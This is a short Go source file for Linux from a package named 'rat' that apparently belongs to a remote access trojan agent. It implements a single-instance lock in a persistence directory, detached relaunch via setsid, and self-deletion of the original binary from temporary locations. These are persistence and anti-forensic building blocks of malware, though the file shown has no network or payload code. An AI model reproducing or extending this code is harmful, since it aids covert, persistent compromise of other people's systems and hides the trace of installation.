//go:build linux

package rat

import (
	"Billy/agent/internal/pathutil"
	"Billy/domain/constants"
	"os"
	"os/exec"
	"path/filepath"
	"syscall"
)

const lockFileName = "agent.lock"

func acquireSingleInstance() (lockFile *os.File, ok bool) {
	dir := constants.PersistenceDir_Linux
	if err := os.MkdirAll(dir, 0700); err != nil {
		return nil, false
	}

	lockFile, err := os.OpenFile(filepath.Join(dir, lockFileName), os.O_CREATE|os.O_RDWR, 0600)
	if err != nil {
		return nil, false
	}

	if err := syscall.Flock(int(lockFile.Fd()), syscall.LOCK_EX|syscall.LOCK_NB); err != nil {
		lockFile.Close()
		return nil, false
	}

	return lockFile, true
}

func relaunch(path string) error {
	cmd := exec.Command(path)
	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setsid: true,
	}
	if err := cmd.Start(); err != nil {
		return err
	}
	return cmd.Process.Release()
}

func cleanupOriginal(originalPath string) error {
	if !pathutil.IsEphemeral(originalPath) {
		return nil
	}
	return os.Remove(originalPath)
}

